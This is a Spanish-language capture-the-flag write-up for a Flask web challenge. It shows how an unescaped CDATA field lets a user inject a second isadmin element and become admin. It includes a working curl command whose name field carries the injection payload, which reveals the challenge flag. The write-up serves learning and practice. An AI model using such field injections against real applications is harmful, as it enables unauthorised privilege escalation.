# XML-kontroll 2

**Categoría:** Web · **Objetivo:** `http://xmlkontroll2.challs.crate.nu` · **Puntos:** 1000

Una app en Flask con `/settings` que recibe `name` y `country` por multipart y los mete sin sanitizar dentro de bloques `CDATA` en un XML que luego parsea en el servidor. Además el formulario trae `?debug=0`: si lo pones a `?debug=1`, el servidor te imprime tal cual el XML que acaba de construir.

## 1. Inyección de CDATA bien balanceada

El XML que genera por defecto es:

```xml
<user>
  <isadmin>false</isadmin>
  <name><![CDATA[testuser]]></name>
  <country><![CDATA[se]]></country>
</user>
```

Como no escapan `]]>`, puedes cerrar el bloque `CDATA`, cerrar `</name>`, inyectar un segundo `<isadmin>true</isadmin>`, y volver a abrir `<name><![CDATA[` para que el `]]></name>` final de la plantilla no rompa el parser (si no cierras `</name>` primero te da HTTP 500). Como el deserializador del backend se queda con el **último** `<isadmin>` que lee, pasas a ser admin y el feed muestra una noticia oculta con la flag.

![Terminal transparente (fondo waifu): prueba de inyección CDATA con curl](/capturas/waifu_cyber.jpg)

```console
~/ctf/xml-kontroll-2 $ curl -s -X POST "http://xmlkontroll2.challs.crate.nu/settings?debug=1" \
  -F 'name=]]></name><isadmin>true</isadmin><name><![CDATA[' \
  -F 'country=se' | grep -o 'cratectf{[^}]*}'
cratectf{...}
```

## Comprobación

Confirmado en plataforma: la noticia solo para administradores ("Stulen kunddata från dataintrång nu till salu på dark web") devuelve la flag en texto plano.
